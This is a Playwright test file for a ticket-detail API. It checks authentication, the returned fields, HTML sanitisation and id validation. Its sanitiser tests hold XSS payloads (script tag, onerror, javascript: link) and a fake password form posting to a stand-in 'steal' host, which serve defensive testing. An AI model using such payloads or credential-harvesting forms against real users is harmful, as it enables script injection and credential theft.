import { test, expect } from "@playwright/test";
import { ADMIN, AGENT, signInViaApi } from "./support/auth";
import {
  newInboundEmail,
  sendEmailExpectingNewTicket,
} from "./support/inbound-email";
import {
  ALLOWED_TICKET_DETAIL_FIELDS,
  readTicket,
  TICKETS_URL,
} from "./support/tickets";

// GET /api/tickets/:id — the app's first path parameter, and the first consumer
// anywhere of `bodyHtmlSanitized`.
//
// Every ticket here is created through the webhook rather than seeded, so each
// test owns its row: five workers share one truncated-per-run database, and an
// id is the only identity that cannot collide.

test.describe("Ticket detail API — who may read one", () => {
  test("is 401 without a session", async ({ request }) => {
    const created = await sendEmailExpectingNewTicket(
      request,
      newInboundEmail("detail-401"),
    );

    const response = await readTicket(request, created.id);

    expect(response.status()).toBe(401);
    expect(await response.json()).toEqual({ error: "unauthenticated" });
  });

  // The same authorization decision the list made, and it has to be asserted
  // again because it is a different router entry: `requireAuth` alone, no
  // `requireAdmin`. Working tickets is what an agent is for.
  test("answers an agent session", async ({ request }) => {
    const created = await sendEmailExpectingNewTicket(
      request,
      newInboundEmail("detail-agent"),
    );

    await signInViaApi(request, AGENT);
    const response = await readTicket(request, created.id);

    expect(response.status()).toBe(200);
    const { ticket } = await response.json();
    expect(ticket.id).toBe(created.id);
  });

  test("answers an admin session too", async ({ request }) => {
    const created = await sendEmailExpectingNewTicket(
      request,
      newInboundEmail("detail-admin"),
    );

    await signInViaApi(request, ADMIN);
    const response = await readTicket(request, created.id);

    expect(response.status()).toBe(200);
    expect((await response.json()).ticket.id).toBe(created.id);
  });

  // No per-row authorization, and this test is here to say that is a decision
  // rather than an omission. Tickets are a shared pool any agent may work
  // (`_resources/project/requirements.md` §2), so an agent reading a ticket
  // nobody assigned to them is correct today. The day a ticket belongs to one
  // agent, this is the test that has to change — and the root CLAUDE.md names
  // this route as where IDOR would land.
  test("lets an agent read a ticket that is not theirs", async ({ request }) => {
    const created = await sendEmailExpectingNewTicket(
      request,
      newInboundEmail("detail-shared-pool"),
    );

    await signInViaApi(request, AGENT);
    const response = await readTicket(request, created.id);

    expect(response.status()).toBe(200);
    expect((await response.json()).ticket.assignedTo).toBeNull();
  });
});

test.describe("Ticket detail API — what it returns", () => {
  test("carries the detail fields and nothing else", async ({ request }) => {
    const email = newInboundEmail("detail-field-set");
    const created = await sendEmailExpectingNewTicket(request, {
      ...email,
      bodyHtml: "<p>Hello</p>",
    });

    await signInViaApi(request, AGENT);
    const response = await readTicket(request, created.id);
    const { ticket } = await response.json();

    // The whole sorted key set, not a subset: a route that selected every
    // column would satisfy any "the fields I want are present" assertion.
    expect(Object.keys(ticket).sort()).toEqual(ALLOWED_TICKET_DETAIL_FIELDS);
  });

  // **The spec `sanitize-body-html.ts` asked for in advance.** The raw column
  // is still in the database — the webhook's own answer proves that — and this
  // endpoint is the one that must not hand it out. Asserted twice over,
  // because the two failures look different: `bodyHtml` appearing as a key, and
  // its value turning up under the sanitised key.
  test("never hands out the raw html column", async ({ request }) => {
    // Three ways of running code and two ways of not: the dangerous half has to
    // be gone from what this endpoint answers, and the ordinary half has to
    // survive — that second direction is what fails if somebody "hardens" the
    // sanitiser into stripping everything.
    const dangerous =
      '<p>Hi</p><script>alert(1)</script>' +
      '<img src="x" onerror="alert(1)">' +
      '<a href="javascript:alert(1)">bad</a>' +
      '<b>bold</b><a href="https://example.com/ok">a real link</a>';
    const created = await sendEmailExpectingNewTicket(request, {
      ...newInboundEmail("detail-raw-html"),
      bodyHtml: dangerous,
    });

    // The webhook saw the raw markup, so the column really does hold it — which
    // is what makes the absence below a narrowing rather than an empty input.
    expect(created.bodyHtml).toBe(dangerous);

    await signInViaApi(request, AGENT);
    const { ticket } = await (await readTicket(request, created.id)).json();

    expect(ticket).not.toHaveProperty("bodyHtml");
    for (const dangerousPart of ["<script>", "onerror", "javascript:"]) {
      expect(ticket.bodyHtmlSanitized).not.toContain(dangerousPart);
    }
    expect(ticket.bodyHtmlSanitized).toContain("<p>Hi</p>");
    expect(ticket.bodyHtmlSanitized).toContain("<b>bold</b>");
    expect(ticket.bodyHtmlSanitized).toContain('href="https://example.com/ok"');
  });

  // The write half of the 2026-11-22 security finding. `<form>` and `<input>`
  // run no code, so DOMPurify's defaults kept them and a stranger's email could
  // render a credential prompt on `/tickets/:id`. `FORBIDDEN_BODY_HTML_TAGS` in
  // `core/sanitize-html.ts` is what refuses them, and this proves the *stored*
  // column no longer carries them while the raw one still does.
  //
  // The render pass has its own test in `TicketBody.test.tsx`, because a row
  // written before that list existed still reaches the component.
  test("strips form UI from the stored column, keeping the evidence raw", async ({
    request,
  }) => {
    const formHtml =
      '<form action="https://elsewhere.example/steal" method="post">' +
      "<label>Password</label><input name=\"password\" type=\"password\">" +
      "<button>Verify</button></form><p>Real message</p>";
    const created = await sendEmailExpectingNewTicket(request, {
      ...newInboundEmail("detail-form-html"),
      bodyHtml: formHtml,
    });

    expect(created.bodyHtml).toContain("<form");

    await signInViaApi(request, AGENT);
    const { ticket } = await (await readTicket(request, created.id)).json();

    for (const tag of ["<form", "<input", "<button", "<label"]) {
      expect(ticket.bodyHtmlSanitized).not.toContain(tag);
    }
    expect(ticket.bodyHtmlSanitized).toContain("<p>Real message</p>");
  });

  test("answers the plain-text body as the sender wrote it", async ({
    request,
  }) => {
    // The column a ticket with no HTML part falls back to, which is what the
    // page renders for every seeded row. Newlines included: the body is
    // deliberately not trimmed or reflowed anywhere.
    const body = "Hi,\n\nThe total does not match my order.";
    const created = await sendEmailExpectingNewTicket(request, {
      ...newInboundEmail("detail-plain-body"),
      body,
    });

    await signInViaApi(request, AGENT);
    const { ticket } = await (await readTicket(request, created.id)).json();

    expect(ticket.body).toBe(body);
    expect(ticket.bodyHtmlSanitized).toBeNull();
  });

  // **This comment read "nothing in the app can assign a ticket yet" until
  // 2026-11-24**, when `PATCH /api/tickets/:id` arrived and made the positive
  // case assertable — it is in `tickets-api-assign.spec.ts`, which proves the
  // relation comes back as `{ id, name }` and that a read afterwards agrees.
  // What is left here is the other half, and it is still worth its own test:
  // a ticket the webhook created is in the shared pool, so this endpoint has to
  // answer `null` rather than omit the key or invent a placeholder.
  test("reports a ticket nobody has picked up as unassigned", async ({
    request,
  }) => {
    const created = await sendEmailExpectingNewTicket(
      request,
      newInboundEmail("detail-unassigned"),
    );

    await signInViaApi(request, AGENT);
    const { ticket } = await (await readTicket(request, created.id)).json();

    expect(ticket.assignedTo).toBeNull();
  });
});

test.describe("Ticket detail API — what it refuses", () => {
  test("is 404 for an id no ticket has", async ({ request }) => {
    await signInViaApi(request, AGENT);

    // Well past anything a run creates, and a valid positive integer — so this
    // reaches the database and comes back empty, which is the 404 branch
    // rather than the parse one.
    // Under `int4`'s ceiling (2147483647) on purpose: one past it is a 400, not
    // a 404 — see the loop below.
    const response = await readTicket(request, 2_000_000_000);

    expect(response.status()).toBe(404);
    expect(await response.json()).toEqual({ error: "ticket_not_found" });
  });

  // One test per way the parse can refuse, because they refuse for different
  // reasons and a single schema change can lose one of them: `abc` is not a
  // number, `1.5` is not an integer, `0` and `-1` are not positive, and
  // `99999999999999999999` is past the safe-integer range zod's `.int()`
  // checks. A route reading `Number(req.params.id)` by hand would accept
  // several of these.
  // `2147483648` is the case that found a bug rather than confirming one: it is
  // a perfectly valid *safe* integer, so zod's `.int()` passed it, and it is one
  // past `int4`'s ceiling, so Prisma threw and the route answered
  // `500 internal_error`. The `.max()` on the schema is what makes it a 400, and
  // the gap sat exactly between the two bounds the other cases name.
  for (const id of [
    "abc",
    "1.5",
    "0",
    "-1",
    "2147483648",
    "99999999999999999999",
  ]) {
    test(`is 400 for an id of ${id}`, async ({ request }) => {
      await signInViaApi(request, AGENT);

      const response = await readTicket(request, id);

      expect(response.status()).toBe(400);
      expect(await response.json()).toEqual({ error: "invalid_params" });
    });
  }

  // The guard order: `requireAuth` is on the router, so it answers before the
  // id is ever parsed. A signed-out caller learns nothing about whether an id
  // is valid, which is the right way round — and a route that validated first
  // would turn this into a 400.
  test("refuses a signed-out caller before it judges the id", async ({
    request,
  }) => {
    const response = await readTicket(request, "abc");

    expect(response.status()).toBe(401);
    expect(await response.json()).toEqual({ error: "unauthenticated" });
  });

  // The list lives at the same prefix and answers 200, so a client that lost
  // its id would silently read the list instead of failing. The server cannot
  // stop that — this test is here to record which URL is which.
  test("is the list, not a ticket, with no id at all", async ({ request }) => {
    await signInViaApi(request, AGENT);

    const response = await request.get(`${TICKETS_URL}/`);

    expect(response.status()).toBe(200);
    expect(await response.json()).toHaveProperty("total");
  });
});
